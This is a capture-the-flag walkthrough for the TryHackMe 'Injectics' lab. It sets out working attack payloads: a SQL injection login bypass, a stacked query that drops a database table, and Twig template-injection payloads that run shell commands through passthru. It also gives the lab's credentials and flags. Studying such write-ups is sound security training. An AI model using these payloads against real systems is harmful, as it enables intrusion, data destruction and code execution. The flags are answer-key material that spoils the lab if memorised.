# **Injectics**

Room: https://tryhackme.com/room/injectics

**Author:** xG//05t\
**Date:** December 27, 2026

> **Disclaimer:** This walkthrough is for educational purposes only. All activity took place against an authorized TryHackMe lab machine.

> **Note:** The target IP for this run was `10.64.164.16`. The IP and `PHPSESSID` values change with each instance.

> **Note:** The path to the admin panel drops the `users` table. `mail.log` points to this route and it is destructive.

## **Summary**

Injectics is a PHP web application that falls to three separate injections. A comment in the homepage source exposed `mail.log`, which disclosed default credentials and the condition that activates them: the `users` table being deleted or corrupted. SQL injection at the login gave a session as `dev`. A stacked query in the leaderboard edit form dropped `users`, and the Injectics service rebuilt the table with the default credentials. Those credentials opened the admin panel and the first flag. The admin profile page passed the First Name value into a Twig 2.14.0 template, which gave command execution as `www-data` and the second flag.

| Question | Flag |
|---|---|
| Q1: What is the flag value after logging into the admin panel? | `THM{INJECTICS_ADMIN_PANEL_007}` |
| Q2: What is the content of the hidden text file in the flags folder? | `THM{5735172b6c147f4dd649872f73e0fdea}` |

## **Attack Chain**

```text
rustscan / nmap: 22 (SSH), 80 (Apache, PHP)
  -> homepage HTML comment references mail.log
  -> mail.log discloses default credentials and the restore trigger
  -> SQL injection on functions.php, session as dev
  -> stacked query in edit_leaderboard.php drops the users table
  -> Injectics service restores users with the default credentials
  -> superadmin login at adminLogin007.php (Q1 flag)
  -> composer.json discloses Twig 2.14.0
  -> SSTI in the First Name field, rendered on dashboard.php
  -> sort('passthru') runs commands as www-data
  -> read flags/5d8af1dc14503c7e4bdc8e51a3469f48.txt (Q2 flag)
```

## **1. Reconnaissance**

Set the target and scan all ports with `rustscan`, passing the open ports to `nmap` for service detection. The output below is trimmed to the relevant lines.

```bash
IP=10.64.164.16
ping -c1 $IP
rustscan -a $IP --ulimit 5000 -b 500 -- -Pn -n -sV -sC -oN injectics.nmap
```

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 62 Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-title: Injectics Leaderboard
```

The `PHPSESSID` cookie identified a PHP application with session handling. Port 80 was the attack surface.

## **2. Web Enumeration**

### **Homepage Source**

```bash
curl -s http://$IP | tee homepage.html
```

Two developer comments sat at the bottom of the page:

```html
<!-- Website developed by John Tim - dev@injectics.thm-->

<!-- Mails are stored in mail.log file-->
```

### **Exposed Mail Log**

The file was served from the web root.

```bash
curl -s http://$IP/mail.log | tee mail.log
```

The email described a service that runs every minute and inserts default credentials into the `users` table if the table is deleted or corrupted.

```text
| Email                     | Password                |
|---------------------------|-------------------------|
| superadmin@injectics.thm  | superSecurePasswd101    |
| dev@injectics.thm         | devPasswd123            |
```

This set the objective. Removing the `users` table causes the Injectics service to install known credentials.

### **Login Pages**

```bash
curl -s http://$IP/login.php | tee login.html
curl -s http://$IP/script.js | tee script.js
curl -s http://$IP/adminLogin007.php | tee adminlogin.html
```

`login.php` linked to a second login at `adminLogin007.php`. The regular login submitted through `script.js`, which held a keyword blocklist:

```javascript
const invalidKeywords = ['or', 'and', 'union', 'select', '"', "'"];
for (let keyword of invalidKeywords) {
    if (username.includes(keyword)) {
        alert('Invalid keywords detected');
        return false;
    }
}
```

The check runs in the browser and covers only `username`. The script then posts `username`, `password`, and `function=login` to `functions.php`. A request sent directly to `functions.php` never passes through the blocklist.

## **3. SQL Injection Login Bypass**

A direct request established the baseline for a failed login.

```bash
curl -si http://$IP/functions.php \
  --data-urlencode "username=test@test.thm" \
  --data-urlencode "password=test" \
  --data-urlencode "function=login"
```

```json
{"status":"error","message":"Invalid email or password"}
```

The bypass was sent from `Burp Repeater`:

```http
POST /functions.php HTTP/1.1
Host: 10.64.164.16
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Cookie: PHPSESSID=r95nvv163k31cunv0oq8mjiag2
Connection: keep-alive

username='||1=1#;&password=superSecurePasswd101&function=login
```

```json
{"status":"success","message":"Login successful","is_admin":"true","first_name":"dev","last_name":"dev","redirect_link":"dashboard.php?isadmin=false"}
```

The payload breaks down as follows:

- `'` closes the string in the query.
- `||` is the MySQL symbol form of `OR`.
- `1=1` makes the condition true.
- `#` comments out the rest of the query, including the password check.

The password value played no part in the bypass. The `PHPSESSID` in the request was now authenticated as `dev`, and `/dashboard.php` loaded with that cookie.

## **4. Stacked Query in the Leaderboard**

The `dev` dashboard had an Edit link on each leaderboard row. Changing USA gold from `22` to `23` produced this request, shown with the browser headers trimmed:

```http
POST /edit_leaderboard.php HTTP/1.1
Host: 10.64.164.16
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=r95nvv163k31cunv0oq8mjiag2

rank=1&country=&gold=23&silver=21&bronze=12345
```

The dashboard showed the new value on the USA row only, which confirmed that the form writes to the database.

The next edit placed a second SQL statement in the Gold field:

```sql
23; DROP TABLE users;#
```

The `;` ended the `UPDATE`, `DROP TABLE users` ran as its own statement, and `#` discarded the remainder. The field is numeric, so no quote was needed. The application responded with:

```text
Seems like database or some important table is deleted. InjecticsService is running to restore it. Please wait for 1-2 minutes.
```

The comment also removed the `WHERE` clause from the original `UPDATE`. Every country showed `23` gold after the restore.

## **5. Admin Panel Access**

After the service restored the table, the default credentials from `mail.log` worked at `http://10.64.164.16/adminLogin007.php`:

```text
superadmin@injectics.thm : superSecurePasswd101
```

The admin dashboard displayed the first flag.

**Q1 Flag:** `THM{INJECTICS_ADMIN_PANEL_007}`

## **6. Server Side Template Injection**

The admin navigation bar added a Home link and a Profile link. Profile opened `update_profile.php`. The First Name value from that page appears in the dashboard greeting.

`composer.json` identified the template engine and its version:

```bash
curl -s http://$IP/composer.json | tee composer.json
```

```json
{
  "require": {
    "twig/twig": "2.14.0"
  }
}
```

Saving a calculation in First Name and reloading `dashboard.php` confirmed that the server evaluates the input:

```twig
{{7*7}}
```

```text
Welcome, 49!
```

## **7. Remote Code Execution**

The Twig `sort` filter accepts a callback and calls it with two list elements. Naming a PHP function as the callback runs that function with the list contents as its arguments. This payload went into First Name:

```twig
{{ ['id', ''] | sort('passthru') }}
```

```text
Welcome, uid=33(www-data) gid=33(www-data) groups=33(www-data) Array!
```

PHP executed `passthru('id', '')`, and `passthru` printed the command output to the page. The list needs two elements because `sort` has nothing to compare with one. The trailing `Array` is the sorted list rendered as text.

## **8. Flag Retrieval**

Each command replaced `id` in the same payload, followed by a reload of `dashboard.php`.

Confirm the working directory:

```twig
{{ ['pwd', ''] | sort('passthru') }}
```

```text
/var/www/html
```

List the web root, which contained the `flags` directory:

```twig
{{ ['ls -lah', ''] | sort('passthru') }}
```

List the `flags` directory:

```twig
{{ ['ls -lah flags', ''] | sort('passthru') }}
```

```text
-rw-rw-r-- 1 ubuntu ubuntu 38 Jul 18 2024 5d8af1dc14503c7e4bdc8e51a3469f48.txt
```

Read the file:

```twig
{{ ['cat flags/5d8af1dc14503c7e4bdc8e51a3469f48.txt', ''] | sort('passthru') }}
```

```text
Welcome, THM{5735172b6c147f4dd649872f73e0fdea} Array!
```

**Q2 Flag:** `THM{5735172b6c147f4dd649872f73e0fdea}`

## **Credentials Recovered**

| Account | Password | Source |
|---|---|---|
| `superadmin@injectics.thm` | `superSecurePasswd101` | `mail.log`, used at `adminLogin007.php` |
| `dev@injectics.thm` | `devPasswd123` | `mail.log`, not used |

## **Key Takeaways**

- A page source comment led to `mail.log`, which described the route to admin. Read the source before running wordlists.
- A client side blocklist identifies the parameter the developer considered vulnerable.
- A recovery mechanism is attack surface when an attacker can cause the failure it responds to.
- Harmless arithmetic confirms template injection before any command runs.
- Dependency files such as `composer.json` name the engine and version, which determines the payload syntax.
